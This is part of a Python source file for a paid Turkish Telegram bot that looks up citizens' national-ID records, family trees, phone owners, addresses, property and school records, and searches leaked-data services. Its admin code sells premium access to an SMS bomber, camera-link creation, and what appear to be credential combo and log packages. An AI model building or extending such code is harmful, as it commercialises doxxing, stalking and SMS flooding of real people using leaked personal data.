        st["il"] = text.upper()
        st["step"] = "il_confirm"
        USER_STATES[uid] = st
        bot_instance.reply_to(
            msg,
            f"🏙 İl olarak kaydedildi:\n<code>{html.escape(st['il'])}</code>\n\nOnaylıyor musunuz?",
            parse_mode="HTML",
            reply_markup=_adsoyad_confirm_kb("il"),
        )
        return True
    if step == "ilce":
        st["ilce"] = text.upper()
        st["step"] = "ilce_confirm"
        USER_STATES[uid] = st
        bot_instance.reply_to(
            msg,
            f"📍 İlçe olarak kaydedildi:\n<code>{html.escape(st['ilce'])}</code>\n\nOnaylıyor musunuz?",
            parse_mode="HTML",
            reply_markup=_adsoyad_confirm_kb("ilce"),
        )
        return True
    # confirm aşamasında metin gelirse düzelt gibi davran
    if step and step.endswith("_confirm"):
        base = step.replace("_confirm", "")
        st["step"] = base
        USER_STATES[uid] = st
        bot_instance.reply_to(msg, "✏️ Yeni değer için tekrar yazın veya butonları kullanın.")
        return True
    return True


def _process_turkey(msg, tool, bot_instance):
    uid = msg.from_user.id
    # Ad soyad wizard
    if tool == "adsoyad":
        if not turkey_can_query(uid):
            bot_instance.reply_to(
                msg, turkey_no_balance_text(uid),
                reply_markup=turkey_packages_kb(), parse_mode="HTML",
            )
            return
        _start_adsoyad_wizard(msg.chat.id, uid, bot_instance)
        return
    if tool == "vesika":
        bot_instance.reply_to(
            msg,
            "❌ Vesika sorgusu kaldırıldı.\n🎓 E-Okul kullanabilirsiniz.",
            reply_markup=turkey_kb(uid),
            parse_mode="HTML",
        )
        return
    param = (msg.text or "").strip()
    l = lang(uid)
    if tool in ("tc", "tcpro", "aile", "ailepro", "sulale", "tcgsm", "eokul", "tapu", "adres"):
        if not (param.isdigit() and len(param) == 11):
            bot_instance.reply_to(msg, s(uid, "invalid_tc"))
            return
    elif tool == "gsmtc":
        clean = re.sub(r"\D", "", param).lstrip("0")
        if not (clean.isdigit() and len(clean) == 10):
            bot_instance.reply_to(msg, s(uid, "invalid_gsm"))
            return
        param = clean
    elif tool == "adaparsel":
        if "," not in param:
            bot_instance.reply_to(msg, "❌ Format: İl,İlçe")
            return

    if not turkey_can_query(uid):
        bot_instance.reply_to(
            msg, turkey_no_balance_text(uid),
            reply_markup=turkey_packages_kb(), parse_mode="HTML",
        )
        return

    sm = bot_instance.reply_to(msg, s(uid, "processing"))
    api_cfg = TURKIYE_API.get(tool)
    if not api_cfg:
        bot_instance.edit_message_text("❌ Geçersiz araç.", msg.chat.id, sm.message_id)
        return
    qparams = {}
    if tool == "adaparsel":
        pts = param.split(",")
        qparams = {"il": pts[0].strip().upper(), "ilce": pts[1].strip().upper()}
        if len(pts) > 2 and pts[2].strip():
            qparams["ada"] = pts[2].strip()
        if len(pts) > 3 and pts[3].strip():
            qparams["parsel"] = pts[3].strip()
    elif tool == "gsmtc":
        qparams = {"gsm": param}
    else:
        qparams = {"tc": param}

    if not turkey_use_query(uid):
        try:
            bot_instance.edit_message_text(
                turkey_no_balance_text(uid), msg.chat.id, sm.message_id,
                parse_mode="HTML", reply_markup=turkey_packages_kb(),
            )
        except Exception:
            bot_instance.reply_to(
                msg, turkey_no_balance_text(uid),
                reply_markup=turkey_packages_kb(), parse_mode="HTML",
            )
        return

    url = turkey_build_url(tool, qparams)

    data, err = _api_get(url)
    if err:
        bot_instance.edit_message_text(err, msg.chat.id, sm.message_id)
        return
    result = _fmt_generic(f"{TURKIYE_API[tool]['icon']} {TURKIYE_API[tool][l]}", data, param, "Türkiye Sorgu")
    _send_txt_result(
        msg.chat.id, sm.message_id, bot_instance,
        f"Turkey_{tool}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", result,
        s(uid, "tr_caption", tool=tool.upper(), param=param,
          date=datetime.now().strftime("%d.%m.%Y %H:%M")),
    )



def _process_ls(msg, key, bot_instance):
    uid = msg.from_user.id
    val = msg.text.strip()
    if not val: return
    sm = bot_instance.reply_to(msg, s(uid, "processing"))
    info = LEAKSIGHTS_API[key]
    url = info["url"].replace("{value}", requests.utils.quote(val))
    data, err = _api_get(url)
    if err:
        bot_instance.edit_message_text(err, msg.chat.id, sm.message_id); return
    l = lang(uid)
    title = f"{info['icon']} LeakSights — {info.get(l, info.get('tr', key))}"
    result = _fmt_generic(title, data, val, "LeakSights ⭐")
    _send_txt_result(msg.chat.id, sm.message_id, bot_instance,
                     f"LS_{key}_{datetime.now().strftime('%Y%m%d_%H%M%S')}.txt", result,
                     s(uid, "ls_caption", val=val, date=datetime.now().strftime("%d.%m.%Y %H:%M")))

def _api_get(url):
    try:
        r = requests.get(url, headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json, text/plain, */*"}, timeout=(10, 45), verify=False)
        # JSON dene (200 dışı da body okunabilir)
        data = None
        try:
            data = r.json()
        except Exception:
            data = None
        if r.status_code == 200:
            if data is not None:
                # API hata alanı
                if isinstance(data, dict):
                    err = data.get("error") or data.get("hata") or data.get("message") or data.get("msg")
                    durum = str(data.get("durum") or data.get("status") or "").lower()
                    if durum in ("basarisiz", "error", "fail", "not_found", "hata"):
                        return None, f"❌ {err or 'Kayıt bulunamadı.'}"
                    if err and not data.get("veri") and not data.get("data") and not data.get("result"):
                        # sadece error dönmüş olabilir
                        low = str(err).lower()
                        if "geçersiz" in low or "izin" in low or "endpoint" in low:
                            return None, f"❌ {err}"
                return data, None
            # JSON değil ama 200
            body = (r.text or "").strip()
            if body:
                return {"sonuc": body[:4000]}, None
            return None, "❌ API boş yanıt verdi. Tekrar dene."
        # Hata status
        if isinstance(data, dict):
            err = data.get("error") or data.get("hata") or data.get("message") or data.get("msg")
            if err:
                return None, f"❌ {err}"
        if r.status_code in (502, 503, 504):
            return None, "⏳ Servis meşgul. Biraz sonra tekrar dene."
        if r.status_code == 404:
            return None, "❌ Kayıt bulunamadı / endpoint yok."
        if r.status_code == 400:
            return None, "❌ Geçersiz istek veya endpoint desteklenmiyor."
        return None, f"❌ Sorgu yapılamadı (HTTP {r.status_code}). Tekrar dene."
    except (requests.Timeout, requests.exceptions.ReadTimeout, requests.exceptions.ConnectTimeout):
        return None, "⏳ Sunucu yanıt vermedi. Lütfen tekrar dene."
    except requests.exceptions.ConnectionError:
        return None, "🌐 Bağlantı kurulamadı. Lütfen tekrar dene."
    except Exception as e:
        err = str(e).lower()
        if "timed out" in err or "timeout" in err or "connectionpool" in err:
            return None, "⏳ Sunucu yanıt vermedi. Lütfen tekrar dene."
        if "connection" in err or "name or service" in err:
            return None, "🌐 Bağlantı kurulamadı. Lütfen tekrar dene."
        print(f"[API_GET] {e}")
        try:
            log_bot_error("api_get", e)
        except Exception:
            pass
        return None, "❌ Sorgu şu an yapılamadı. Tekrar dene."


def _fmt_generic(title, data, queried, header_extra=""):
    now = datetime.now().strftime("%d.%m.%Y %H:%M:%S")
    lines = ["=" * 60, f" {title}", "=" * 60, f" Aranan  : {queried}", f" Tarih   : {now}", "=" * 60, ""]
    try:
        data = _lmnx_sanitize(data)
    except Exception:
        pass
    def _dump(obj, indent=0):
        prefix = "  " * indent
        if isinstance(obj, dict):
            for k, v in obj.items():
                if v is None or str(v).strip() == "":
                    continue
                kl = str(k).lower().strip()
                if kl in ("auth", "developer", "author", "by", "credit", "credits", "telegram", "tg"):
                    v = "@dijitaliz"
                elif isinstance(v, str) and "jessy" in v.lower():
                    v = "@dijitaliz" if str(v).strip().startswith("@") else "dijitaliz"
                if isinstance(v, (dict, list)):
                    lines.append(f"{prefix}• {k}:")
                    _dump(v, indent + 1)
                else:
                    lines.append(f"{prefix}• {k}: {v}")
        elif isinstance(obj, list):
            for i, item in enumerate(obj, 1):
                lines.append(f"{prefix}[{i}]")
                _dump(item, indent + 1)
                lines.append("")
        else:
            if str(obj).strip():
                lines.append(f"{prefix}{obj}")
    _dump(data)
    lines += ["", "=" * 60, f" {header_extra} — 🕵🏻 Cyber Search", " Developer: @dijitaliz", "=" * 60]
    return chr(10).join(lines)


def _send_txt_result(chat_id, status_mid, bot_instance, fname, content, caption):
    try:
        with open(fname, "w", encoding="utf-8") as f: f.write(content)
        with open(fname, "rb") as f: bot_instance.send_document(chat_id, f, caption=caption)
        os.remove(fname)
        try: bot_instance.delete_message(chat_id, status_mid)
        except: pass
    except Exception as e:
        try: bot_instance.edit_message_text(f"❌ {e}", chat_id, status_mid)
        except: pass

def _process_addbot(msg, bot_instance):
    uid = msg.from_user.id
    token = (msg.text or "").strip()
    # /addbot TOKEN formatı da gelsin
    if token.startswith("/addbot"):
        parts = token.split(maxsplit=1)
        token = parts[1].strip() if len(parts) > 1 else ""
    if ":" not in token or len(token) < 30:
        bot_instance.reply_to(
            msg,
            "❌ Geçersiz token formatı!\n"
            "Örnek: <code>123456789:AAHxxxxxxxx</code>",
            parse_mode="HTML"
        )
        return
    if token == BOT_TOKEN:
        bot_instance.reply_to(msg, "❌ Ana botun token'ı eklenemez!")
        return
    wait = bot_instance.reply_to(msg, "⏳ Token doğrulanıyor ve bot başlatılıyor...")
    try:
        success, info = _spawn_bot(token, uid)
        if success:
            bot_instance.edit_message_text(
                f"✅ <b>Bot eklendi!</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                f"🤖 Bot: <b>@{info}</b>\n"
                f"🔑 Token: <code>{token[:15]}...{token[-6:]}</code>\n"
                f"👤 Sahip: {msg.from_user.first_name or uid}\n"
                f"📌 Durum: 🟢 Çalışıyor\n\n"
                f"<i>Bot aynı özelliklerle ayağa kalktı.</i>",
                msg.chat.id, wait.message_id, parse_mode="HTML"
            )
        else:
            bot_instance.edit_message_text(
                f"❌ <b>Bot eklenemedi</b>\n━━━━━━━━━━━━━━━━━━━━━\n"
                f"Sebep: <code>{info}</code>\n\n"
                f"• Token doğru mu?\n"
                f"• BotFather'da bot silinmedi mi?\n"
                f"• Railway'de process limit olabilir",
                msg.chat.id, wait.message_id, parse_mode="HTML"
            )
    except Exception as e:
        try:
            bot_instance.edit_message_text(f"❌ Hata: <code>{e}</code>", msg.chat.id, wait.message_id, parse_mode="HTML")
        except:
            bot_instance.reply_to(msg, f"❌ Hata: {e}")


def _handle_php2py_document(msg, bot_instance):
    uid = msg.from_user.id
    doc = msg.document
    fname = doc.file_name or "code.php"
    wait = bot_instance.reply_to(msg, "🔄 PHP → Python çevriliyor...")
    try:
        file_info = bot_instance.get_file(doc.file_id)
        raw = bot_instance.download_file(file_info.file_path)
        try:
            php_src = raw.decode("utf-8")
        except UnicodeDecodeError:
            php_src = raw.decode("latin-1", errors="ignore")
        if not php_src.strip():
            bot_instance.edit_message_text("❌ Dosya boş.", msg.chat.id, wait.message_id)
            return
        _send_php2py_result(msg, bot_instance, php_src, fname, wait_id=wait.message_id)
    except Exception as e:
        try:
            bot_instance.edit_message_text(f"❌ {e}", msg.chat.id, wait.message_id)
        except:
            bot_instance.reply_to(msg, f"❌ {e}")


def _send_php2py_result(msg, bot_instance, php_src, fname="code.php", wait_id=None):
    try:
        py_code = _php_to_python(php_src)
        out_name = re.sub(r"\.php$", "", fname, flags=re.I) + ".py"
        if not out_name.endswith(".py"):
            out_name += ".py"
        path = f"/tmp/{uuid.uuid4().hex}_{out_name}"
        with open(path, "w", encoding="utf-8") as f:
            f.write(py_code)
        caption = (
            f"✅ <b>PHP → Python tamamlandı</b>\n"
            f"📄 Kaynak: <code>{fname}</code>\n"
            f"🐍 Çıktı: <code>{out_name}</code>\n"
            f"⚠️ Elle kontrol etmen önerilir."
        )
        with open(path, "rb") as f:
            bot_instance.send_document(msg.chat.id, f, caption=caption, parse_mode="HTML")
        if wait_id:
            try:
                bot_instance.delete_message(msg.chat.id, wait_id)
            except:
                pass
        try:
            os.remove(path)
        except:
            pass
    except Exception as e:
        if wait_id:
            try:
                bot_instance.edit_message_text(f"❌ Çeviri hatası: <code>{e}</code>", msg.chat.id, wait_id, parse_mode="HTML")
                return
            except:
                pass
        bot_instance.reply_to(msg, f"❌ Çeviri hatası: {e}")


def _ipinfo_lookup(ip: str) -> str:
    """Ücretsiz IP sorgu: ipwho.is (HTTPS) → yedek ip-api.com"""
    ip = (ip or "").strip()
    if not ip:
        return "❌ IP girilmedi."
    # basit doğrulama
    if not re.match(r"^[\d.:a-fA-F]+$", ip) and ip.lower() not in ("me", "self"):
        # domain verilmiş olabilir — yine dene
        pass
    data = None
    source = ""
    # 1) ipwho.is
    try:
        r = requests.get(f"https://ipwho.is/{quote(ip, safe='')}", timeout=12, verify=False)
        if r.status_code == 200:
            j = r.json()
            if j.get("success") is not False and (j.get("ip") or j.get("country")):
                data = j
                source = "ipwho.is"
    except Exception as e:
        print(f"[IPINFO] ipwho.is: {e}")
    # 2) yedek ip-api.com (HTTP free)
    if not data:
        try:
            r = requests.get(
                f"http://ip-api.com/json/{quote(ip, safe='')}?fields=status,message,country,countryCode,regionName,city,zip,lat,lon,timezone,isp,org,as,query,mobile,proxy,hosting",
                timeout=12,
            )
            if r.status_code == 200:
                j = r.json()
                if j.get("status") == "success":
                    data = {
                        "ip": j.get("query"),
                        "country": j.get("country"),
                        "country_code": j.get("countryCode"),
                        "region": j.get("regionName"),
                        "city": j.get("city"),
                        "postal": j.get("zip"),
                        "latitude": j.get("lat"),
                        "longitude": j.get("lon"),
                        "timezone": {"id": j.get("timezone")} if j.get("timezone") else {},
                        "connection": {
                            "isp": j.get("isp"),
                            "org": j.get("org"),
                            "asn": j.get("as"),
                        },
                        "security": {
                            "mobile": j.get("mobile"),
                            "proxy": j.get("proxy"),
                            "hosting": j.get("hosting"),
                        },
                    }
                    source = "ip-api.com"
                else:
                    return f"❌ {j.get('message') or 'IP bulunamadı.'}"
        except Exception as e:
            print(f"[IPINFO] ip-api: {e}")
    if not data:
        return "❌ IP bilgisi alınamadı. Tekrar dene."

    conn = data.get("connection") or {}
    sec = data.get("security") or {}
    tz = data.get("timezone") or {}
    if isinstance(tz, str):
        tz_id = tz
    else:
        tz_id = tz.get("id") or tz.get("timezone") or "—"

    def yn(v):
        if v is True:
            return "⚠️ Evet"
        if v is False:
            return "✅ Hayır"
        return "—"

    lines = [
        "═" * 40,
        " 🌐 IP BİLGİ",
        "═" * 40,
        f" IP        : {data.get('ip') or ip}",
        f" Tip       : {data.get('type') or '—'}",
        "",
        " 📍 KONUM",
        f" Ülke      : {data.get('country') or '—'} ({data.get('country_code') or '—'})",
        f" Bölge     : {data.get('region') or data.get('region_code') or '—'}",
        f" Şehir     : {data.get('city') or '—'}",
        f" Posta     : {data.get('postal') or '—'}",
        f" Koordinat : {data.get('latitude') or '—'}, {data.get('longitude') or '—'}",
        f" Saat dil. : {tz_id}",
        "",
        " 📡 AĞ",
        f" ISP       : {conn.get('isp') or data.get('isp') or '—'}",
        f" Org       : {conn.get('org') or data.get('org') or '—'}",
        f" ASN       : {conn.get('asn') or data.get('asn') or '—'}",
        "",
        " 🔒 GÜVENLİK",
        f" Proxy     : {yn(sec.get('proxy'))}",
        f" Hosting   : {yn(sec.get('hosting'))}",
        f" Mobil     : {yn(sec.get('mobile'))}",
        "",
        f" Kaynak    : {source}",
        "═" * 40,
        " @dijitaliz",
        "═" * 40,
    ]
    return "\n".join(lines)


def _dns_lookup(domain: str) -> str:
    """Ücretsiz DNS: Google DoH + Cloudflare DoH yedek. A/AAAA/MX/NS/TXT."""
    domain = (domain or "").strip().lower()
    domain = domain.replace("http://", "").replace("https://", "").split("/")[0].strip(".")
    if not domain or " " in domain:
        return "❌ Geçerli bir domain gir (örn: google.com)"

    def doh(base, name, rtype):
        try:
            r = requests.get(
                base,
                params={"name": name, "type": rtype},
                headers={"Accept": "application/dns-json"},
                timeout=12,
            )
            if r.status_code == 200:
                return r.json()
        except Exception as e:
            print(f"[DNS] {base} {rtype}: {e}")
        return None

    sources = [
        ("Google DoH", "https://dns.google/resolve"),
        ("Cloudflare", "https://cloudflare-dns.com/dns-query"),
    ]
    types = ["A", "AAAA", "MX", "NS", "TXT"]
    collected = {}
    used = None
    for label, base in sources:
        ok_any = False
        for t in types:
            j = doh(base, domain, t)
            if not j:
                continue
            answers = j.get("Answer") or []
            if answers:
                collected[t] = answers
                ok_any = True
            elif t not in collected:
                collected[t] = []
        if ok_any:
            used = label
            break

    if not used:
        return "❌ DNS yanıtı alınamadı. Domaini kontrol et / tekrar dene."

    lines = [
        "═" * 40,
        f" 🔎 DNS SORGU — {domain}",
        "═" * 40,
        f" Kaynak: {used}",
        "",
    ]
    type_names = {"A": "IPv4 (A)", "AAAA": "IPv6 (AAAA)", "MX": "Mail (MX)", "NS": "Name Server", "TXT": "TXT"}
    any_rec = False
    for t in types:
        ans = collected.get(t) or []
        if not ans:
            continue
        any_rec = True
        lines.append(f" ▸ {type_names.get(t, t)}")
        for a in ans[:8]:
            data = a.get("data") or "—"
            ttl = a.get("TTL", "—")
            lines.append(f"   • {data}  (TTL {ttl})")
        lines.append("")
    if not any_rec:
        lines.append(" Kayıt bulunamadı (NXDOMAIN veya boş).")
        lines.append("")
    lines += ["═" * 40, " @dijitaliz", "═" * 40]
    return "\n".join(lines)


def _process_special_tool(msg, tool, bot_instance):
    uid = msg.from_user.id
    val = msg.text.strip()
    sm = bot_instance.reply_to(msg, s(uid, "processing"))
    if tool == "proxycheck": result = _proxycheck(val)
    else:
        domain = val.replace("http://", "").replace("https://", "").split("/")[0]
        result = _urlscan(domain)
    if len(result) > 4096:
        for i in range(0, len(result), 4096):
            bot_instance.send_message(msg.chat.id, f"<code>{result[i:i + 4096]}</code>")
        try: bot_instance.delete_message(msg.chat.id, sm.message_id)
        except: pass
    else: bot_instance.edit_message_text(f"<code>{result}</code>", msg.chat.id, sm.message_id)

def _process_generic_tool(msg, tool, bot_instance):
    uid = msg.from_user.id
    val = (msg.text or "").strip()
    sm = bot_instance.reply_to(msg, s(uid, "processing"))
    try:
        if tool == "ipinfo":
            result = _ipinfo_lookup(val)
            body = f"<pre>{html.escape(result[:3500])}</pre>"
            try:
                bot_instance.edit_message_text(body, msg.chat.id, sm.message_id, parse_mode="HTML")
            except Exception:
                bot_instance.send_message(msg.chat.id, result[:3500])
            return
        if tool == "dns":
            result = _dns_lookup(val)
            body = f"<pre>{html.escape(result[:3500])}</pre>"
            try:
                bot_instance.edit_message_text(body, msg.chat.id, sm.message_id, parse_mode="HTML")
            except Exception:
                bot_instance.send_message(msg.chat.id, result[:3500])
            return
        base = TOOLS_API.get(tool)
        if not base:
            bot_instance.edit_message_text("❌ Araç bulunamadı.", msg.chat.id, sm.message_id)
            return
        resp = requests.get(base + quote(val, safe=""), timeout=20, verify=False)
        try:
            out = json.dumps(resp.json(), indent=2, ensure_ascii=False)
        except Exception:
            out = resp.text or ""
        safe = html.escape(out[:3500])
        body = "✅ <b>" + html.escape(tool.upper()) + "</b>\n<pre>" + safe + "</pre>"
        try:
            bot_instance.edit_message_text(body, msg.chat.id, sm.message_id, parse_mode="HTML")
        except Exception:
            bot_instance.send_message(msg.chat.id, "✅ " + tool.upper() + "\n" + out[:3500])
    except Exception as e:
        try:
            bot_instance.edit_message_text("❌ " + html.escape(str(e)[:300]), msg.chat.id, sm.message_id, parse_mode="HTML")
        except Exception:
            bot_instance.send_message(msg.chat.id, "❌ " + str(e))


def _proxycheck(ip):
    try:
        r = requests.get(f"https://proxycheck.io/v3/{ip}?vpn=1&asn=1&risk=1&port=1", timeout=15, verify=False)
        if r.status_code != 200: return f"❌ HTTP {r.status_code}"
        d = r.json()
        if ip not in d: return "❌ IP bulunamadı."
        info = d[ip]; loc = info.get("location", {}); det = info.get("detections", {}); net = info.get("network", {})
        lines = ["=" * 60, " 🛡️ PROXYCHECK.IO", "=" * 60, f" IP: {ip}", "",
                 " 📡 AĞ", f"  ASN        : {net.get('asn','—')}",
                 f"  Sağlayıcı  : {net.get('provider','—')}", f"  Hostname   : {net.get('hostname','—') or '—'}", "",
                 " 📍 KONUM", f"  Ülke  : {loc.get('country_name','—')} ({loc.get('country_code','—')})",
                 f"  Şehir : {loc.get('city_name','—')}", f"  TZ    : {loc.get('timezone','—')}", "",
                 " 🔍 TESPİT",
                 f"  Proxy    : {'⚠️ Evet' if det.get('proxy') else '✅ Hayır'}",
                 f"  VPN      : {'⚠️ Evet' if det.get('vpn') else '✅ Hayır'}",
                 f"  TOR      : {'⚠️ Evet' if det.get('tor') else '✅ Hayır'}",
                 f"  Hosting  : {'⚠️ Evet' if det.get('hosting') else '✅ Hayır'}",
                 f"  Risk     : {det.get('risk',0)}%", "",
                 "=" * 60, " @dijitaliz", "=" * 60]
        return "\n".join(lines)
    except Exception as e: return f"❌ {e}"

def _urlscan(domain):
    try:
        r = requests.get(f"https://urlscan.io/api/v1/search/?q={domain}",
                         headers={"User-Agent":"Mozilla/5.0"}, timeout=15, verify=False)
        if r.status_code != 200: return f"❌ HTTP {r.status_code}"
        results = r.json().get("results", [])
        if not results: return f"🔍 {domain} için sonuç bulunamadı."
        lines = ["=" * 60, f" 🔍 URLSCAN.IO — {domain}", "=" * 60, ""]
        for i, res in enumerate(results[:5], 1):
            task = res.get("task", {}); page = res.get("page", {})
            lines += [f" SONUÇ #{i}", f"  URL    : {task.get('url','—')}", f"  IP     : {page.get('ip','—')}",
                      f"  Ülke   : {page.get('country','—')}", f"  Başlık : {page.get('title','—')}",
                      f"  Durum  : {page.get('status','—')}", ""]
        lines += ["=" * 60, " @dijitaliz", "=" * 60]
        return "\n".join(lines)
    except Exception as e: return f"❌ {e}"

def _run_predunyam(chat_id, uid, bot_instance):
    try:
        r = requests.get(TOOLS_API["predunyam"], timeout=10, verify=False)
        bot_instance.send_message(chat_id, f"💎 <b>PreDunyam</b>\n<code>{r.text[:4000]}</code>")
    except Exception as e:
        bot_instance.send_message(chat_id, f"❌ {e}")

def _handle_admin_cb(call, action, bot_instance):
    uid = call.from_user.id; cid = call.message.chat.id; mid = call.message.message_id
    try:
        if action == "maint":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            now_on = is_maintenance()
            set_maintenance(not now_on)
            state = "AÇIK 🛠️" if is_maintenance() else "KAPALI ✅"
            detail = "Kullanıcılar botu kullanamaz (sen hariç)." if is_maintenance() else "Bot normale döndü."
            bot_instance.send_message(
                cid,
                f"🛠️ <b>Bakım modu: {state}</b>\n{detail}",
                parse_mode="HTML"
            )
            return
        if action == "status":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            bot_instance.send_message(cid, bot_status_text(), parse_mode="HTML")
            return
        if action == "errors":
            try:
                bot_instance.answer_callback_query(call.id)
            except Exception:
                pass
            bot_instance.send_message(cid, error_summary_text(1), parse_mode="HTML")
            return
        if action == "stats":
            tu, prem_pu, osint_pu, tc, tch = get_bot_stats()
            txt = (f"📊 <b>BOT İSTATİSTİK</b>\n{'─' * 30}\n"
                   f"👥 Toplam Kullanıcı: <b>{tu}</b>\n📧 Hotmail Premium: <b>{prem_pu or 0}</b>\n"
                   f"🌍 OSINT Premium: <b>{osint_pu or 0}</b>\n📦 Toplam Combo: <b>{tc or 0}</b>\n"
                   f"🔍 Toplam Sorgu: <b>{tch or 0}</b>")
            try: bot_instance.edit_message_text(txt, cid, mid)
            except: bot_instance.send_message(cid, txt)
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        elif action == "prem_users":
            conn = sqlite3.connect(DB_PATH); c = conn.cursor()
            c.execute("SELECT user_id,username,first_name,premium_date,premium_osint_date,premium_log_date FROM users WHERE is_premium=1 OR is_premium_osint=1 OR is_premium_log=1")
            users = c.fetchall(); conn.close()
            if not users:
                try: bot_instance.answer_callback_query(call.id, "Henüz premium kullanıcı yok.")
                except: pass
                return
            txt = "⭐ <b>PREMIUM KULLANICILARI</b>\n"
            for row in users:
                u_id, uname, fname = row[0], row[1], row[2]
                prem_date = row[3] if len(row) > 3 else None
                osint_date = row[4] if len(row) > 4 else None
                log_date = row[5] if len(row) > 5 else None
                txt += f"👤 @{uname or fname or u_id}\n"
                if prem_date: txt += f"   📧 Hotmail: {prem_date}\n"
                if osint_date: txt += f"   🌍 OSINT: {osint_date}\n"
                if log_date: txt += f"   📂 LOG: {log_date}\n"
                txt += "\n"
            try: bot_instance.edit_message_text(txt[:4096], cid, mid)
            except: bot_instance.send_message(cid, txt[:4096])
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        elif action == "prem_log":
            logs = get_premium_logs(20)
            if not logs:
                try: bot_instance.answer_callback_query(call.id, "Log yok.")
                except: pass
                return
            txt = "📋 <b>PREMIUM LOG</b>\n"
            for u_id, uname, package, amount, date in logs:
                txt += f"👤 @{uname or u_id}  📦 {package}  💰 {amount}⭐  📅 {date}\n"
            try: bot_instance.edit_message_text(txt[:4096], cid, mid)
            except: bot_instance.send_message(cid, txt[:4096])
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            return
        elif action == "give_premium":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_give_premium"}
            bot_instance.send_message(
                cid,
                "⭐ <b>Premium Ver</b>\n"
                "Kullanıcı <b>Telegram ID</b> gir (önerilen):\n"
                "Örnek: <code>123456789</code>\n"
                "veya botu kullanmış @kullaniciadi",
                parse_mode="HTML"
            )
            return
        elif action.startswith("give_hotmail_"):
            try:
                tid = int(action.split("_")[-1])
            except Exception:
                bot_instance.answer_callback_query(call.id, "Hatalı ID", show_alert=True); return
            _admin_give_premium_hotmail(call, tid, str(tid), bot_instance); return
        elif action.startswith("give_osint_"):
            try:
                tid = int(action.split("_")[-1])
            except Exception:
                bot_instance.answer_callback_query(call.id, "Hatalı ID", show_alert=True); return
            _admin_give_premium_osint(call, tid, str(tid), bot_instance); return
        elif action.startswith("give_capture_"):
            try:
                tid = int(action.split("_")[-1])
            except Exception:
                bot_instance.answer_callback_query(call.id, "Hatalı ID", show_alert=True); return
            _admin_give_premium_capture(call, tid, str(tid), bot_instance); return
        elif action.startswith("give_log_"):
            try:
                tid = int(action.split("_")[-1])
            except Exception:
                bot_instance.answer_callback_query(call.id, "Hatalı ID", show_alert=True); return
            _admin_give_premium_log(call, tid, str(tid), bot_instance); return
        elif action == "lmnx_give":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            bot_instance.send_message(
                cid,
                "😈 <b>SearchX Premium Ver</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━\n"
                "📅 1 Günlük\n"
                "📆 1 Haftalık\n"
                "🗓 1 Aylık\n"
                "♾️ Ömür boyu\n\n"
                "Paket seç:",
                reply_markup=searchx_admin_give_kb(),
                parse_mode="HTML"
            )
            return
        elif action == "log_give":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_log_give"}
            bot_instance.send_message(
                cid,
                "📂 <b>LOG Premium Ver</b>\nTelegram ID gir:\n<code>123456789</code>",
                parse_mode="HTML"
            )
            return
        elif action == "sms_give":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_sms_give"}
            bot_instance.send_message(
                cid,
                "💣 <b>SMS Bomber Premium Ver</b>\n"
                "Kullanıcı Telegram ID gir (önerilen):\n"
                "<code>123456789</code>\n\n"
                "Sınırsız SMS bomber hakkı verilir.",
                parse_mode="HTML"
            )
            return
        elif action == "camera_give":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_camera_give"}
            bot_instance.send_message(
                cid,
                "📷 <b>Kamera Üyelik Ver</b>\n"
                "Telegram ID gir:\n"
                "<code>123456789</code>\n\n"
                "Sınırsız kamera link oluşturma hakkı verilir.",
                parse_mode="HTML"
            )
            return
        elif action == "aiimg_give":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_aiimg_give"}
            bot_instance.send_message(
                cid,
                "🎨 <b>AI Image Bakiye Ver</b>\nFormat: <code>USER_ID MIKTAR</code>\nÖrnek: <code>123456789 20</code>",
                parse_mode="HTML"
            )
            return
        elif action == "aiimg_take":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_aiimg_take"}
            bot_instance.send_message(
                cid,
                "➖ <b>AI Image Bakiye Al</b>\nFormat: <code>USER_ID MIKTAR</code>\nÖrnek: <code>123456789 5</code>",
                parse_mode="HTML"
            )
            return
        elif action == "accid_give":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_tgid_give"}
            bot_instance.send_message(cid, "🆔 TG-ID Bakiye Ver (birlesik servis)\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return
        elif action == "accid_take":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_tgid_take"}
            bot_instance.send_message(cid, "➖ TG-ID Bakiye Al\n<code>USER_ID MIKTAR</code>", parse_mode="HTML")
            return
        elif action == "remove":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_remove"}
            bot_instance.send_message(cid, "👤 <b>Premium Kaldır</b>\nTelegram ID gir:\n<code>123456789</code>", parse_mode="HTML")
            return
        elif action == "ban":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_ban"}
            bot_instance.send_message(
                cid,
                "🚫 <b>Kullanıcı Banla</b>\n"
                "Telegram ID gir:\n<code>123456789</code>\n"
                "(veya botu kullanmış @kullanici)",
                parse_mode="HTML"
            )
            return
        elif action == "unban":
            try: bot_instance.answer_callback_query(call.id)
            except: pass
            USER_STATES[uid] = {"action": "adm_unban"}
            bot_instance.send_message(
                cid,
                "✅ <b>Ban Kaldır</b>\nTelegram ID gir:\n<code>123456789</code>",
                parse_mode="HTML"
            )
            return
        elif action == "banned":
            banned = get_banned_users()
            if not banned: bot_instance.send_message(cid, "📭 Yasaklı kullanıcı bulunamadı.")
            else:
